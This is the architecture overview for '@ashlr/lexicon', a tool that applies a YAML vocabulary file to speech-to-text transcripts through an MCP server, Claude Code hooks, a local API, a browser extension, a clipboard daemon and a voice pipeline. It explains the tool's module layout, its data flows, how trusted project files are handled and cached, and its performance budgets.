# Architecture

How the pieces fit and why they were built that way, for anyone about to change the code. [CONTRACT.md](CONTRACT.md) is the companion: this page is the shape and the reasoning, that one is the signatures.

`@ashlr/lexicon` is one YAML file plus the ways to apply it: an MCP server, Claude Code hooks, a local HTTP API with a browser extension and a menu bar app on top, a local voice pipeline, a clipboard daemon, and exports into dictation apps. Everything below is written against [CONTRACT.md](CONTRACT.md) and `src/core/types.ts`.

## Module map

```text
src/
  util/                     the bottom layer: dependency-free, imported directly by everything above
    errors.ts               errorMessage(): the message for anything thrown, without `any`
    json.ts                 read/merge/write for the JSON configs this tool edits (settings.json, trust.json, serve.json)
    which.ts                findOnPath(): locate an executable without spawning which/where
    atomic.ts               write a temp sibling, then rename over the target
    package.ts              findPackageRoot(), readPackageVersion()
    xdg.ts                  XDG Base Directory resolution, in one place
    cli-hint.ts             cliCommand(): a `lexicon` command named with its `npx @ashlr/lexicon` form, for text an agent relays
    shell.ts                quoting for printed commands (POSIX shell, or PowerShell on Windows)
    jsonc.ts                JSON-with-comments configs: parse, and edit only the keys this tool owns
    bounded-read.ts         read a file someone else put there with a size and time bound
    fs.ts                   readFileIfPresent(): a file's bytes or text, undefined only when it is missing
    record.ts               object-shape predicates
    entry.ts                isMainModule(): entry-point guard for directly run modules
    hash.ts                 synchronous sha256 helper for checksums, digests and ids
    builtins.ts             node:crypto and node:child_process loaded on first use, off the hook's and MCP server's startup
    compile-cache.ts        enableCompileCache(): Node's on-disk compile cache beside the global lexicon, for the hook entry and the CLI
    flag-output.ts          entryFlagOutput(): the --version / --help answers the lean MCP and hook entry stubs print before loading a bundle
    repo-path.ts            joinGitPath(): turn forward-slash git paths into platform paths
    debug.ts                debugRequested(): the shared --debug / LEXICON_DEBUG=1 flag check
    sleep.ts                sleep(ms) timer helper
    text.ts                 browser-safe string helpers (stripBom)
    xml.ts                  XML entity escaping and decoding for exports and service files
    yaml.ts                 loadYaml(): the lazy yaml import (default-export fallback for the CJS bundle)
  core/                     pure library, no CLI or MCP concerns
    types.ts                shared types; dependency-free
    caps.ts                 numbers and name lists help text and tool schemas need at startup; imports nothing
    sanitize.ts             the display/model string rules (strip/sanitize/neutralize,
                            unencodable units); no zod, so io and trust load it alone
    schema.ts               zod schemas, parseLexicon(), LIMITS; re-exports sanitize.ts
    store.ts                path resolution, YAML read/write, global+project merge,
                            addTerm / removeTerm / recordHits, the project-write trust gate,
                            per-user hit counts (hits.json), the parsed-YAML caches (parse-cache.json,
                            and project-parse-cache.json for the last trusted project file),
                            the last global parse failure (parse-failure.json),
                            the compiled matcher index cache (index-cache.json, loadMatcherIndex)
    trust.ts                trust registry (trust.json): isTrusted, trustProject, refreshTrust, listTrusted
    parsed-hash.ts          the sha256 of the bytes a project file was parsed from, for the trust gate
    spellings.ts            canonical and alias folding (trimmed, lowercased, NFC)
    edit-check.ts           a cheap look at what a hand edit changed, for the hook's stale-global path
    matcher.ts              the public face: buildIndex(), findReplacements(), phoneticKey(), similarity()
    matcher/                its parts: build (the index), text (folding, metaphone, edit distance),
                            tokenize (windows, and the code/URL/path spans to leave alone), tuning (every threshold),
                            enumeration (text about spelling that must survive), serialize (the index as JSON)
    stoplist.ts             STOPLIST: 3398 common English words that block phonetic and fuzzy guesses
    normalize.ts            normalize() applies replacements; diffSummary()
    matching.ts             the matcher slice store.ts and `lexicon normalize` import lazily, so commands
                            that never match text (list, path, remove) skip the matcher's startup cost
    suggest.ts              suggestAliases(): likely STT misspellings of a canonical
    suggestTerms.ts         suggestTerms(): alias / term / never / stale proposals from voice history, hits and the repo
    learn.ts                parseCorrection(), learnCorrection(), suggestCanonicalFor()
    conflict-note.ts        the wording of a learn/add conflict; pure, so the extension reuses it
    pending.ts              pending-aliases.yaml: hook-detected corrections queued for review
    notes.ts                the empty-result and skipped-project notes every surface shares
    collate.ts              one locale-independent text order for every machine
    redact.ts               strips credentials from upstream text and configured URLs
    shell.ts                re-exports util/shell.ts quoting as public core API
    stats.ts                computeStats(): counts, top terms, never-hit terms
    harvest.ts              harvestRepo(): candidate terms from a codebase
    import-sources.ts       vocabulary import sources (lexicon import --guided, import_vocabulary); never writes
    import-preview.ts       the candidate data shown before an import
    packs.ts                listPacks(), loadPack(), installPack(): the curated lexicons in packs/*.yaml
    registry.ts             community pack registry: publish and install packs from git
    demo.ts                 demonstrate(): the before/after pair the setup wizard and the site both show
    exporters/              exportLexicon(), one file per format (16)
    importers/              importLexicon(), detectImportFormat(), one file per format (8)
    index.ts                the only cross-module import path; the npm package entry point
  daemon/
    clipboard.ts            clipboard watcher (lexicon daemon): loop mode and --once for shortcuts
    clipboard-backends.ts   pbcopy (macOS), wl / xclip / xsel (Linux), powershell (Windows) + PATH detection
    expander.ts             the pure expansion core: a state machine over keystrokes in one text field
    expander-server.ts      the opt-in resident expander (lexicon daemon --expander): local socket, NDJSON
    fast-client.ts          the CLI side: list/stats/path/export ask the resident daemon first, 100 ms timeout
  serve/
    config.ts               serve.json: port, bearer token (0600), allowedOrigins; isOriginAllowed()
    server.ts               createServer(): node:http, 12 endpoints, auth, CORS, body caps, per-cwd lexicon cache
    info.ts                 SERVER_FEATURES: the stable discovery contract for API clients
    defaults.ts             DEFAULT_PORT (41733), split out so help text can name it without the core
    index.ts                public entry: createServer() plus the serve.json helpers
  voice/
    process.ts              locate ffmpeg / whisper-cli, exec and detached spawn, install hints
    devices.ts              audio input device listing (avfoundation, pulse/alsa, dshow)
    models.ts               ggml model resolution and first-run download from Hugging Face
    recorder.ts             ffmpeg recording, toggle state file, stop with grace period
    transcribe.ts           whisper-cli invocation with the lexicon as --prompt, transcript cleanup
    history.ts              voice/history.jsonl (newest 1000 lines)
    voice.ts                runVoice, runVoiceToggle, runVoiceStatus, runVoiceListDevices; exit codes 0/1/2/3
  cli/
    index.ts                bin: lexicon; answers lone version flags, enables the compile cache, tries the daemon fast read, otherwise loads run.ts
    run.ts                  CLI dispatch, handshake, cwd validation and error handling
    program.ts              lightweight commander wiring; handlers loaded on command execution
    args.ts                 IO interface, argument parsing and usage-error helpers
    cli-entry.ts            package name, $LEXICON_CLI, resolveCliEntry(): which file the installers point at
    io.ts                   re-exports args.ts helpers, plus bold/dim/safe/renderTable
    json-output.ts          the `--json` envelope (schemaVersion 1, ok) around each command's payload
    exit-codes.ts           the exit code table: 0 success, 1 failure, with named reasons
    dry-run-plan.ts         marks successful --dry-run previews with plan: true
    client-names.ts         client and dictation-app names for --help, without loading the installers
    import-limit.ts         the largest input lexicon import reads, without loading the importers
    lexicon-edit-hint.ts    the `lexicon edit` command a parse error names
    handshake.ts            lexicon --ashlr-handshake: the Ashlr companion handshake v1
    prompt.ts               dependency-free readline prompter used by the interactive commands
    claude-settings.ts      merging hooks into Claude Code's settings.json
    serve-paths.ts          launchd plist and systemd unit paths for lexicon serve --install
    commands.ts             init/add/remove/list/normalize/harvest/export/path
    cmd-doctor.ts           doctor
    doctor-fix.ts           doctor --fix: preview by default, --apply with a backup of every file
    doctor-config-read.ts   the bounded reads doctor uses on other clients' MCP configs
    companions.ts           doctor's companion section (Locus, ashlr-md handshakes)
    phantom-presence.ts     doctor's value-free Phantom presence check
    cmd-import.ts           import
    cmd-import-guided.ts    import --guided: the vocabulary import wizard
    cmd-install.ts          install [client]
    cmd-uninstall.ts        uninstall [client]
    cmd-trust.ts            trust, untrust
    cmd-learn.ts            learn, stats
    cmd-pending.ts          pending list/accept/reject (hook-queued corrections)
    cmd-pack.ts             pack list/add/remove/show/search/update/validate
    cmd-terms.ts            terms / terms add
    cmd-test-select.ts      test-select (changed files to test runners)
    cmd-review.ts           the interactive walkthroughs: harvest --add, review, edit
    cmd-serve.ts            serve (foreground, --show, --status, --pair, --install/--uninstall)
    cmd-voice.ts            voice
    cmd-suggest.ts          suggest
    cmd-setup.ts            setup: the seven-step wizard, built on the installers above
    setup/                  its parts: types (the vocabulary), detect (machine probing), steps (the steps themselves)
  hooks/
    user-prompt-submit.ts   Claude Code hook for SessionStart and UserPromptSubmit (lexicon hook)
    plugin-entry.ts         the plugin's hook entry: enables Node's compile cache, then loads the hook bundle
  mcp/
    server.ts               stdio MCP server "lexicon": 21 tools, 3 resources, 2 prompts (npm run build replaces
                            dist/mcp/server.js with an esbuild bundle of it; `node dist/mcp/server.js` still runs)
    npm-entry.ts            the lexicon-mcp bin (dist/mcp/npm-entry.js): enables Node's compile cache, then
                            imports the server bundle, the same shape plugin/hook.mjs has
    shared.ts               per-server context, result wrappers, guarded(), the lazy loadCore()
    annotations.ts          every tool's readOnly / destructive / idempotent / openWorld hints, in one table
    tools/                  index.ts (TOOL_REGISTRARS, the advertised order) and one module per family:
                            terms, harvest, packs, setup, trust

plugin/
  mcp-server.mjs            esbuild bundle of src/mcp/plugin-entry.ts: enables Node's compile cache, imports mcp-main.mjs (committed)
  mcp-main.mjs              esbuild bundle of src/mcp/server.ts, every dependency inlined (committed)
  hook.mjs                  esbuild bundle of src/hooks/plugin-entry.ts: enables Node's compile cache, imports hook-main.mjs (committed)
  hook-main.mjs             esbuild bundle of src/hooks/user-prompt-submit.ts (committed)
extension/
  manifest.json, src/       Manifest V3 browser extension; core.ts is the browser-safe slice of src/core
  dist/, dist-firefox/      build output (npm run build:extension)
apps/macos/LexiconBar/      SwiftPM menu bar app that drives the CLI as subprocesses
apps/windows/               C#/.NET 8 Windows tray app (portable core unit-tested; UIA half unverified)
packaging/homebrew/         the Homebrew formula (published to ashlrai/homebrew-tap)
site/                       the demo page (GitHub Pages) and, after build, install.sh
web/                        the Next.js site for lexicon.ashlr.ai, with its own package.json (serves /llms.txt, /llms-full.txt, /mcp.json)
packs/                      the curated starter packs, one YAML file each (lexicon pack add)
registry/                   index.example.yaml, the community pack registry format, and an example pack
scripts/
  build-bundle.mjs          produces plugin/*.mjs (npm run build:bundle; the daily CI suite runs check:bundle)
  build-extension.mjs       produces extension/dist, dist-firefox and the zips
  extension-manifest.mjs    the Firefox manifest (gecko id, strict_min_version 140)
  build-macos-app.sh        builds and ad-hoc signs apps/macos/build/LexiconBar.app
  build-site.mjs            produces site/dist including install.sh
  gen-cli-docs.ts           produces docs/CLI.md from every command's --help
  install.sh                the curl | sh installer
  make-signing-identity.sh  the reusable ad-hoc identity the macOS app is signed with
  smoke.mjs                 runs the built CLI, hook and MCP server end to end (npm run smoke)
  smoke-home.mjs            the temp HOME and lexicon copy smoke.mjs runs in, so it writes nothing into the repo
  check-links.mjs           every relative markdown link and anchor resolves (npm run check:links)
  check-facts.mjs           every number the docs state is re-derived from the code (npm run check:facts)
  check-server-json.mjs     server.json agrees with package.json (npm run check:server-json)

.claude-plugin/plugin.json  Claude Code plugin manifest; declares the plugin MCP server inline (node ${CLAUDE_PLUGIN_ROOT}/plugin/mcp-server.mjs)
.claude-plugin/marketplace.json  marketplace manifest (claude plugin marketplace add ashlrai/lexicon)
.mcp.json                   project MCP server entry for working in this repo (node plugin/mcp-server.mjs, relative to the repo root)
hooks/hooks.json            plugin hook entries, SessionStart + UserPromptSubmit (node ${CLAUDE_PLUGIN_ROOT}/plugin/hook.mjs)
skills/lexicon/SKILL.md     when the agent should normalize, learn, suggest, harvest, set up, diagnose
commands/lexicon.md         the /lexicon slash command
tests/                      vitest, one file per module, e2e.test.ts for subprocess journeys, fixtures/fake-repo for harvest
                            (vitest also runs the few src/**/*.test.ts files colocated with their module, and bench/**/*.test.ts)
test/                       hook-main-sonar.test.mjs, one of the node --test files npm test runs before vitest
bench/                      accuracy benchmarks: synthetic corpus and synthesized speech through whisper.cpp
```

Rules: ESM with `.js` suffixes on relative imports, NodeNext resolution, no default exports, no `any` in public signatures, Node 20 or newer. Cross-module core imports use `../core/index.js`, except dependency-free `core/caps.js` and `core/types.js` metadata needed during startup. `src/util/` is imported directly by path from every layer because it sits below all of them and imports nothing back. Shell quoting lives in `util/shell.ts`, re-exported through the core API. `src/core` never imports from `cli`, `mcp`, `hooks`, `daemon`, `serve` or `voice`. The MCP server loads the core through `shared.ts`'s memoized `loadCore()` and dynamically imports CLI handlers inside tool calls, so the agent-native tools and terminal share one code path without loading those handlers during initialize. `guarded()` awaits the core before a tool body runs; resources and prompts await the server load function. Keep the core barrel and CLI handlers out of the static MCP graph: mixing static and dynamic imports of the heavy graph can make esbuild wrap shared zod classes and break the plugin bundle.

## Data flow

The lexicon is applied at several points. Each is independent; use one or all.

### 1. Post-STT, via MCP (any agent)

```text
  mic
   |
   v
+--------+   transcript   +-----------+  normalize_transcript  +-------------+
|  STT   | -------------> |  agent    | ---------------------> | lexicon-mcp |
| (theirs)|               | (Claude,  | <--------------------- |  (stdio)    |
+--------+                |  Codex..) |   output + diff        +------+------+
                          +-----+-----+                               |
                                |  learn_correction                   v
                                |  ("it's Ashlr.AI not Ashler")  ~/.config/lexicon/lexicon.yaml
                                +------------------------------> + ./.lexicon.yaml (if trusted)
```

The agent decides when to call the tool. `lexicon://me` gives it the vocabulary up front so it can also self-correct without a tool call. The learn loop closes the other direction: when the user corrects a spelling, the agent calls `learn_correction` and the misheard form becomes an alias, so the next `normalize_transcript` fixes it. `suggest_canonical` covers the gap in between (a garbled word that matched nothing yet) with "did you mean X?" candidates.

The same server carries the agent-native tools (`setup_lexicon`, `lexicon_doctor`, `install_client`, `trust_project`, `import_dictionary`, `suggest_terms`, `apply_suggestion`, `serve_status`), which call the CLI handlers and return their reports as data. See the decision log.

### 2. Pre-model, via Claude Code hooks

```text
  session start (startup, resume, clear, compact)
   |
   v
+----------------+  stdin JSON {hook_event_name: SessionStart}  +---------------+
|  Claude Code   | -------------------------------------------> | plugin/hook.mjs|
|  SessionStart  | <------------------------------------------- |  (< 200ms)    |
+-------+--------+  additionalContext: "## Voice lexicon" table +---------------+
        |           (capped at ~4000 chars; untrusted project
        v            file named by path only; an empty lexicon
  model knows every canonical spelling                 gets a once-a-day "offer setup" note instead)

  /voice or typed prompt
   |
   v
+----------------+  stdin JSON {hook_event_name: UserPromptSubmit, prompt, cwd}  +---------------+
|  Claude Code   | ------------------------------------------------------------> | plugin/hook.mjs|
|  UserPrompt    | <------------------------------------------------------------ |  (< 200ms)    |
|  Submit        |  additionalContext note                                       +-------+-------+
+-------+--------+                                                                       |
        |                                                                                v
        v                                                                        normalize(prompt)
  model sees: original prompt                                                    parseCorrection(prompt)
              + "Voice lexicon corrections for this prompt (the user dictated; apply these):
                 "Ashler" -> "Ashlr.AI" (alias, 1.00)
                 Corrected prompt:
                 tell Ashlr.AI to ship it"
              + (when the prompt is itself a correction)
                "The user is correcting a spelling: "Ashler" should be "Ashlr.AI".
                 Call the lexicon learn_correction tool with heard: "Ashler", meant: "Ashlr.AI".
                 If "Ashler" contains words that are not part of the misspelled name, pass only the name.
                 Then continue with the rest of the message."
                (and the "Ashler" the user is correcting is left out of the corrected prompt and the hits)
```

One file handles both events, dispatched on `hook_event_name`. The prompt is not rewritten. Claude Code does not allow hooks to mutate the prompt, so the hook adds context instead: the diff plus the fully corrected prompt, so the model can use either. When nothing changes the hook prints nothing at all. The `lexicon` skill tells the agent that when this note is present it should apply the corrected prompt and skip its own `normalize_transcript` call. The correction note only asks; the model makes the `learn_correction` call, so the hook never writes. See the decision log.

### 3. Pre-agent, via clipboard daemon or dictation app export

```text
  dictation app --> clipboard --> lexicon daemon --> clipboard --> paste anywhere
                                 (pbpaste/pbcopy, wl-clipboard, xclip/xsel or PowerShell; loop guard)

  lexicon export wispr|superwhisper|macos|espanso|...  -->  the app's own dictionary
  lexicon import <their dictionary>                     <--  what the app already knows
```

These fix the text before any agent sees it, at the cost of being per-machine (daemon) or per-app (export). Importers run the export path backwards so an existing dictionary seeds the lexicon instead of being retyped; `text`, `csv`, `macos` and `json` round-trip.

The daemon runs on macOS, Linux and Windows. `clipboard-backends.ts` picks the tool from the platform, `WAYLAND_DISPLAY` and PATH (no process is spawned to detect), and every backend treats an empty or non-text clipboard as `''`. `lexicon daemon --once` is the shortcut-friendly form: one read, one write if anything changed, a diff on stdout, exit 0; `--paste` (macOS) sends Cmd+V through `osascript`, which is the only part that needs a permission (Accessibility). The loop mode keeps the same guard against rewriting its own output and re-reads the lexicon when a lexicon file or `trust.json` changed (checked by `stat` before correcting a new clipboard text), and every 5s as a backstop.

### 4. Local API, browser extension and LexiconBar

```text
  browser extension ---- POST /normalize ---->  lexicon serve (127.0.0.1:41733)  ---- loadLexicon(cwd) ---> the same files
  (ChatGPT, Claude.ai,   Authorization: Bearer   node:http, serve.json token 0600,                          + trust gate
   Grok, Gemini, ...)    <--- output + diff ---  CORS for extension origins only                            + recordHits
        |                                              ^          ^
        | fallback when /health fails                  |          |
        v                                        Shortcuts,    LexiconBar (macOS menu bar)
  embedded lexicon (YAML in extension storage)   Raycast,      supervises `lexicon serve` and `lexicon daemon`,
                                                 scripts       hotkeys run `lexicon voice --toggle --json` / `lexicon daemon --once`
```

`lexicon serve` is the bridge for everything that has neither hooks nor MCP. It is `node:http` only, binds loopback, needs a bearer token stored next to the global lexicon with mode 0600, and answers CORS only to `chrome-extension://`, `moz-extension://` and `safari-web-extension://` origins (or exact origins in `serve.json.allowedOrigins`). Every endpoint goes through `loadLexicon()`, so the trust gate and hit counters are the same as the CLI; the lexicon is cached per `cwd` for 2 s and dropped after every write: a write to the global file drops every cwd, a project-scope write only the cwds whose load read that `.lexicon.yaml` (or now resolve to it, when the write created it), and a `/normalize` that counts hits only the cwds whose lexicon holds a matched term. `--install` registers it as a launchd LaunchAgent, a systemd user unit or a Windows Scheduled Task so it is up at login.

The extension's content script intercepts Enter and the send button in the capture phase, asks the background worker for the correction, writes it back through the editor's own `insertText` path (ProseMirror, Lexical, Quill) or the React-safe setter (textareas), shows a toast with Undo, then re-dispatches the original event. The token lives in the worker only. When the API is down the worker falls back to an embedded copy of the lexicon compiled from YAML in extension storage, so a send is never blocked. Details in [EXTENSION.md](EXTENSION.md) and [LOCAL-API.md](LOCAL-API.md).

LexiconBar is a thin native shell: every action is a CLI invocation, and the app parses the CLI's `--json` output. It supervises the daemon and the API as child processes with a restart policy and exposes the two hotkeys the CLI cannot register itself. See [MACOS-APP.md](MACOS-APP.md). `apps/windows/` is the C# port of the same design onto UI Automation, which talks to `POST /normalize` directly instead of shelling out to the CLI; its portable half is unit-tested and its UI Automation half has never been run. See [WINDOWS-APP.md](WINDOWS-APP.md), and [PLATFORMS.md](PLATFORMS.md) for what that means in practice.

### 5. Local voice pipeline

```text
  mic --> ffmpeg (16 kHz mono s16 WAV) --> whisper-cli --prompt "<canonicals>" --> cleanTranscript() --> normalize() --> stdout | clipboard | Cmd+V
                                                                                                             |
                                                                                                             +--> voice/history.jsonl { at, raw, output, model, ms }
                                                                                                             +--> recordHits()
```

`lexicon voice` exists so the lexicon can be exercised end to end with no dictation app and no account. The canonicals go into whisper's `--prompt`, which alone lifts `base.en` term recall from 42% to 67% on the audio benchmark; `normalize()` then fixes what the prompt did not. `--toggle` splits the run into two invocations for hotkeys: the first spawns a detached ffmpeg and writes `voice/recording.json`, the second stops it and transcribes. Exit codes are fixed (`0` ok, `1` error, `2` a tool is missing, `3` nothing heard) so LexiconBar and scripts can branch on them. Every process interaction is injected (`VoiceDeps`), so the tests never touch a microphone. See [VOICE.md](VOICE.md).

### 6. Setup wizard and the suggestion loop

```text
  install.sh | brew | npm  -->  lexicon setup  --> 1. Global lexicon (name, company + suggested aliases)
                                                   2. Starter packs -> lexicon pack add <name>
                                                   3. Repo harvest -> .lexicon.yaml (created, therefore trusted)
                                                   4. Agent clients -> lexicon install <client> --apply
                                                   5. Local API -> lexicon serve --install (asks; under --yes only with --serve)
                                                   6. Dictation app -> lexicon export <app> -> ~/Desktop
                                                   7. Does it work? -> normalize a sentence built from the terms just seeded
                                                      then the summary card (or --json SetupSummary)

  lexicon voice / hooks / MCP / API / daemon  -->  hits + voice/history.jsonl  -->  lexicon suggest  -->  alias | term | never | stale
                                                   (hits.json beside the global lexicon;
                                                    no lexicon file is written)
                                                                                    (or suggest_terms + apply_suggestion from the agent)
```

Setup never re-implements an installer: each step calls the same handler the standalone command uses (`runInit`, `harvestRepo`, `runInstall`, `runServeInstall`, `exportLexicon`), so a rerun is idempotent, `--dry-run` can compute a `SetupPlan` by running the same steps without writing, and `setup_lexicon` can run it non-interactively (`yes: true, json: true`), previewing with `dryRun` until the agent passes `apply: true`. The suggestion loop closes the dogfooding gap: what STT keeps producing next to a known term becomes an `alias` proposal, a capitalised name that recurs in corrected output becomes a `term`, an ordinary word an older rule rewrote becomes a `never`, and a term with no hits after 30 days becomes `stale`. Suggestions are ranked by `confidence * log(1 + count)`; `--yes` auto-applies only at or above 0.80 and never a removal or a harvest candidate. See [SUGGEST.md](SUGGEST.md) and [AGENT-NATIVE.md](AGENT-NATIVE.md).

## File resolution and trust

`resolvePaths()` in `store.ts`:

1. Global: `$LEXICON_PATH`, else `$XDG_CONFIG_HOME/lexicon/lexicon.yaml`, else `~/.config/lexicon/lexicon.yaml`.
2. Project: walk up from `cwd` looking for `.lexicon.yaml`. Stop at the directory containing `.git`, or at `/`. On POSIX a candidate owned by another user (neither the current uid nor root; for a symlink, the link or its target) is passed over and the walk goes on, the rule OpenSSH applies to its config files and git's `safe.directory` to repositories, so a file another account planted in `/tmp` or `/home` is never announced as this repo's. Windows has no meaningful owner in `stat`, so every file is considered there.

`loadLexicon()` merges the two. On a canonical collision (case-insensitive) the project term wins; aliases from both sides are unioned. Settings follow the same precedence. New project files are created at the git root (`defaultProjectPath()`).

Every entry point (`mcp`, `hook`, `cli`, `daemon`, `voice`) reads the file fresh on each call. The local API is the one exception: it caches the loaded lexicon per `cwd` for 2 s and drops the cache after every write (a project-scope write drops only the cwds that read that project file, a hit count only the cwds holding the matched terms), so an edit is visible within two seconds.

The config directory next to the global lexicon also holds `trust.json`, `serve.json`, `onboard-note.json`, `voice/` (history and toggle state) and `models/` (whisper models).

The project file is merged only when it is trusted (`trust.ts`; registry at `<dirname(global)>/trust.json`, keyed by absolute path, pinned to the file's sha256). Otherwise `loadLexicon()` returns global-only with `projectTrust` and `skippedProject` set, and callers report the path without loading the contents. The same gate guards writes: `addTerm` and `removeTerm` with project scope throw `ProjectTrustError` when the target file exists and is untrusted or changed, and every project-scope surface (`add --project`, `import --project`, `learn --project`, `harvest --add`, `review --project`, `suggest --project`, the local API) inherits that. A file the tool creates, or one that is already trusted, is pinned or re-pinned after the write. The MCP tools pass `leaveUntrusted` (`mcpWriteOpts`) unless the file is already trusted, so a model's write skips the gate but pins nothing: a new, untrusted or changed file stays unmerged until the user runs `lexicon trust`.

### The project parse cache and the trust gate

A trusted project file used to cost every prompt a YAML parse, a schema validation and a sha256 (with `node:crypto` loaded just for it), about 30 ms for 200 terms. `loadLexicon` now keeps the parse of the last project file it found trusted (and of up to three before it, see below) in `<dirname(global)>/project-parse-cache.json` (mode 0600), with the exact text it came from and the sha256 of those bytes. Why that does not weaken the gate:

- **Reuse is decided by content, not metadata.** The file is still read in full on every prompt. The entry is used only when its text, encoded as UTF-8, is byte for byte what was just read (decoded text alone is not enough: two invalid byte sequences decode to the same U+FFFD). A size, mtime and inode key was rejected because those can be preserved across a content change (`touch -r`, a same-size rewrite within the clock's resolution, a filesystem that reuses inodes); bytes cannot.
- **The hash is still the hash of the merged bytes.** For identical bytes the stored sha256 is exactly what hashing them would return, and the merged lexicon is the parse of those same bytes. The cache memoizes a pure function of the content; the check "the bytes being merged hash to the pinned value" is unchanged.
- **Trust is still decided by the registry on every load.** `isTrusted` reads `trust.json` and compares, as before, so `lexicon untrust`, a re-pin or a changed file is seen on the next prompt however warm the entry is. The entry is written only right after the gate found the file trusted, and an untrusted file's parse is never cached.
- **Forging the entry gains nothing.** It lives in the global config directory, beside `trust.json` and the global lexicon, both of which are merged without review. Anyone who can write the entry can add a registry entry or a global term instead. Its `sum` (FNV-1a over the hash and the parsed JSON) catches corruption only, and does not claim more.

The prompt hook goes one step further for a file the gate leaves out: it loads with `parseSkipped: false`, so trust is decided before any parse, from the registry and the sha256 of the bytes just read (taken from the entry when the bytes match it), and an untrusted or changed file is never parsed at all. When the registry has no entry for the file's path the answer is `untrusted` whatever the bytes are, so the load does not even read them (up to 2 MB) or the project parse cache; it names the file by path as before. With an entry the bytes are read once and that read is what gets hashed, so there is no window between the bytes hashed and the bytes parsed. With 2000 global terms and an untrusted 20000-term repo file this took the warm prompt from a best 155 ms (median 173 ms) to 140 ms (147 ms). The hook only ever names a skipped file by path, so it has no use for its terms; the parse that follows for a trusted file is of the same bytes the hash covered. With 2000 global terms and an untrusted 200-term repo file, that took the warm prompt from a best 258 ms to 165 ms. `lexicon serve` loads the same way on every route, and so does MCP `normalize_transcript`, since each names a skipped file by path only; both also hand the load to `recordHits`, which otherwise read and parsed the project file a second time to find which file a hit belongs to. The other MCP read-only tools, `suggest_terms`, `add_term`'s conflict check and the CLI's read-only commands (`list`, `normalize`, `export`, `pack list`, `pack search`, `stats`, `suggest`, and `add`'s conflict check) load the same way, and so do the clipboard daemon (each reload of its loop, and `--once`), `lexicon voice` (the whisper prompt and the normalize) and `lexicon setup`'s packs, export and demo steps, which use only the merged terms or the global and trusted files. The MCP tools that do look inside a skipped file (`remove_term` and `learn_correction`, to say a copy is there) keep the default.

Both this cache and the index cache keep up to `CACHE_ENTRIES` (4) entries, least recently used out, so switching between a few repos does not parse or rebuild each time. The main file holds the entry used last, so a prompt in the same repo reads exactly one file as before; the others wait in spill files beside it (`project-parse-cache.<8 hex>.json`, `index-cache.<8 hex>.json`, the hex an FNV-1a of the project path), in the same directory as the main file, never in a repo. An entry moves between the main file and a spill file by `rename`, so its bytes and its 0600 mode are never rewritten, and a spill entry is validated exactly as the main one is (byte for byte for a project file, by key for an index) wherever it is read from. Nothing in the argument above changes: every entry is still a memo of a pure function of content, the registry still decides trust on every load, and a spill file is no easier to forge than `trust.json` beside it. A checksum collision between two paths only costs a miss.

Every trusted project file is cached, whatever its size. Files under `PARSE_CACHE_MIN_BYTES` (8 KB) used to be left out, on the theory that a small file parses in a few milliseconds. Measured, it did not hold: with 2000 global terms, a trusted 10-term repo file (under 700 bytes) cost the warm prompt about 30 to 45 ms and a 100-term one (6.5 KB) about 55 to 65 ms, for the YAML parse and validation in a fresh process plus loading `node:crypto` to hash it. Size has no part in the argument above: an entry is still reused only for identical bytes, still written only for a file the gate has just found trusted, and still only in the global config directory, so caching a small file adds no way in that caching a large one did not. The global parse cache had the same floor and lost it for the same reason: a two-term global lexicon cost the hook about 20 ms of YAML parser load, schema build and validation per prompt (about 30 ms against 10 ms in-process), so it now caches anything long enough to hold a term (`PARSE_CACHE_MIN_BYTES = 32`). The project cache is written beside the global lexicon only, and only once a project file is trusted.

## Why post-STT and pre-model

We cannot change what the recognizer hears. Claude Code, ChatGPT, Codex and local Whisper each own their STT and expose no vocabulary hook. The only text we can reliably touch is the transcript after it exists and before the model acts on it. Every application point above lives in that window. Even `lexicon voice`, which does own its recognizer, applies the lexicon twice: as a prompt bias before recognition and as a rewrite after.

Matching on text instead of audio also makes the lexicon portable: the same YAML works whether the transcript came from Wispr, Whisper, or a phone.

## Performance budget

The hooks run on every prompt and every session start in Claude Code, so they are the tightest constraint.

| Path | Budget | How |
|---|---|---|
| `plugin/hook.mjs`, 1KB prompt | under 200ms end to end, including Node startup. Measured: about 100ms on an M-series Mac with an 8-term lexicon | No network. The parsed lexicon comes from parse-cache.json (and a trusted project file's parse and sha256 from project-parse-cache.json, so neither YAML nor `node:crypto` is loaded; see the trust section) and the compiled index from index-cache.json (`loadMatcherIndex`) when the lexicon is unchanged, so a warm prompt neither parses YAML nor runs `buildIndex()`, and a lexicon write refreshes both caches so the first prompt after `lexicon add` is warm too (2000 terms: about 200 ms, now about 160 ms), also when the hook last matched the global lexicon merged with a trusted project file, and after a project-scope `add`, `remove` or `learn`, a pack install or uninstall (vendored or registry), `lexicon review` and `lexicon edit` (each calls `refreshIndexCache` once its file and trust entry are final); a hand edit of a global file of at least 64 KB is matched against the previous parse and index for the first prompt after it, with a one-line note, while a detached `--refresh-cache` process parses and indexes the new text (5000 terms: about 600 ms in the prompt before, about 150 ms now; SessionStart takes the same path, about 470 ms before, about 95 ms now), and the list items the edit touched are parsed and validated on their own in a few milliseconds (`checkLexiconEdit`), so an edit that broke the file is named in that same prompt, and a global file that does not parse is recorded in parse-failure.json so it is not parsed again on every prompt (5000 terms: about 370 ms, now about 60 ms); V8's compiled code for the bundle comes from the compile cache (Node >= 22.1). `bench/hook-latency.mjs` measures it: 2000 terms, warm, about 150ms on a loaded 4-core Linux VM where it was 250ms before those caches. Exact alias is a single word-boundary regex pass. One bundled file, no module resolution. Matching stops after `HOOK_MATCH_BUDGET_MS` (100ms), so a huge paste against a large lexicon cannot run into the 5 s hook timeout; it gets the corrections from its start. Only the first `HOOK_PROMPT_MAX_CHARS` (50,000) characters are checked at all, because the work before matching is linear in the prompt (a 10 MB paste took 49 s, now about half a second, most of it reading and parsing stdin) |
| `normalize_transcript` | under 50ms for a typical prompt | Same index; server process stays warm. Benchmark: 0.3 ms per sentence including `buildIndex()` |
| `POST /normalize` | a few ms on loopback | Lexicon cached per cwd for 2 s; 1 MB body cap; 64 in-flight requests, then 503 |
| extension send | zero added delay when nothing changes | The worker prechecks the text on a 250 ms debounce while you type; an unchanged send is not intercepted at all |
| `lexicon daemon` | 250ms poll, negligible CPU when idle | one clipboard read per poll (`pbpaste`, `wl-paste`, `xclip -o`, `xsel` or a PowerShell process); skips normalize when text is unchanged |
| `lexicon voice` | about one second hotkey round trip with `base.en` | Transcription is 0.2 to 0.35 s for a short clip on Apple silicon with Metal (`base.en` / `small.en`), plus ffmpeg start-up and the stop grace; `normalize()` is under 5 ms |
